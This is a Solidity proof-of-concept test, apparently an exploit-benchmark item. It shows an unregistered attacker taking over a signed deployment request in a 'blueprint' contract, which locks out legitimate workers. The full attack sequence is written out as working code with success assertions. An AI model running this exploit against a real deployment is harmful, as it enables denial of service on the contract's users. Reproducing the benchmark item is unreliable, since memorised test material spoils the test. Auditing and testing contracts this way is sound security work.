// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L02_r1 is ExhibitHarness {
    address victimSigner = vm.addr(0xA11CE);
    address worker1 = makeAddr("worker1");
    address worker2 = makeAddr("worker2");
    address attacker = makeAddr("attacker");

    function _makeRequest(bytes32 pid, string memory proposal) private returns (bytes32 reqID) {
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        reqID = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        string memory propA = "proposalA";
        string memory propB = "proposalB";

        bytes32 reqA = _makeRequest(pidA, propA);
        bytes32 reqB = _makeRequest(pidB, propB);

        // probe before: legitimate worker picks up an issued request
        vm.prank(worker1);
        bool okBefore = blueprint.submitDeploymentRequest(pidA, reqA);
        assertTrue(okBefore, "probe before failed");

        // attack: unregistered attacker picks up the fresh issued request
        _attacker(attacker);
        vm.prank(attacker);
        bool okAttack = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(okAttack, "attacker pickup failed");

        // attacker is now the recorded worker for reqB
        (, address pickupWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(pickupWorker, attacker, "attacker not recorded as worker");

        // probe after: a fresh legitimate worker cannot pick up reqB anymore
        vm.prank(worker2);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidB, reqB)
        );
        assertFalse(okAfter, "DoS failed: worker2 still picked up");
    }
}
